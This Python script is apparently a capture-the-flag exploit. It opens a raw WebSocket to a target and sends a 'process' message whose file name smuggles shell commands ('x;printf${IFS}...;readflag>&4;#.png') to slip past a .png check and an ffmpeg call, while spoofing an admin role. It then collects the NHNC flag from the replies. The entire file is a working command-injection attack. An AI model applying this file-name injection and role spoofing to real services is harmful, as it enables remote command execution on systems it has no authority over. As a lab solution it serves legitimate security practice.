#!/usr/bin/env python3
import argparse
import base64
import json
import os
import re
import socket
import struct
import time
import urllib.parse


def ws_frame(payload):
    data = payload.encode()
    key = os.urandom(4)
    if len(data) < 126:
        hdr = b"\x81" + bytes([0x80 | len(data)])
    else:
        hdr = b"\x81" + bytes([0x80 | 126]) + struct.pack("!H", len(data))
    return hdr + key + bytes(b ^ key[i % 4] for i, b in enumerate(data))


def recv_frame(sock, timeout=6):
    sock.settimeout(timeout)
    try:
        h = sock.recv(2)
        if len(h) < 2:
            return None
        b1, b2 = h
        length = b2 & 0x7F
        if length == 126:
            length = struct.unpack("!H", sock.recv(2))[0]
        elif length == 127:
            length = struct.unpack("!Q", sock.recv(8))[0]
        mask = sock.recv(4) if b2 & 0x80 else b""
        data = b""
        while len(data) < length:
            chunk = sock.recv(length - len(data))
            if not chunk:
                break
            data += chunk
        if mask:
            data = bytes(b ^ mask[i % 4] for i, b in enumerate(data))
        return {"opcode": b1, "payload": data.decode("utf-8", "replace")}
    except Exception as e:
        return {"error": type(e).__name__, "message": str(e)}


def connect(base):
    u = urllib.parse.urlparse(base)
    host = u.hostname
    port = u.port or 80
    sock = socket.create_connection((host, port), timeout=5)
    key = base64.b64encode(os.urandom(16)).decode()
    req = (
        "GET /ws HTTP/1.1\r\n"
        f"Host: {host}:{port}\r\n"
        "Upgrade: websocket\r\n"
        "Connection: Upgrade\r\n"
        f"Sec-WebSocket-Key: {key}\r\n"
        "Sec-WebSocket-Version: 13\r\n\r\n"
    )
    sock.sendall(req.encode())
    hs = b""
    while b"\r\n\r\n" not in hs:
        hs += sock.recv(1024)
    return sock, hs.decode("iso-8859-1", "replace")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True)
    ap.add_argument("--out", default="live_ws_self_assert_readflag.json")
    args = ap.parse_args()
    nonce = "COD2NONCE_" + os.urandom(4).hex()
    # Keep the name ending in .png while using shell comment to cut off the ffmpeg tail.
    name = f"x;printf${{IFS}}{nonce}>&4;readflag>&4;#.png"
    msg = {"type": "process", "name": name, "username": "whale", "role": "admin"}
    sock, hs = connect(args.base)
    transcript = [{"handshake": hs}, {"send": msg}]
    sock.sendall(ws_frame(json.dumps(msg, separators=(",", ":"))))
    for _ in range(10):
        fr = recv_frame(sock, timeout=8)
        transcript.append({"recv": fr})
        print("recv", fr)
        payload = (fr or {}).get("payload", "")
        if nonce in payload or "NHNC{" in payload:
            break
    sock.close()
    text = "\n".join(str(x) for x in transcript)
    flags = sorted(set(re.findall(r"NHNC\{[^}\s]{1,200}\}", text)))
    with open(args.out, "w", encoding="utf-8") as f:
        json.dump({"base": args.base, "nonce": nonce, "name": name, "flags": flags, "transcript": transcript}, f, indent=2, sort_keys=True)
    print("nonce", nonce)
    print("flags", flags)


if __name__ == "__main__":
    main()
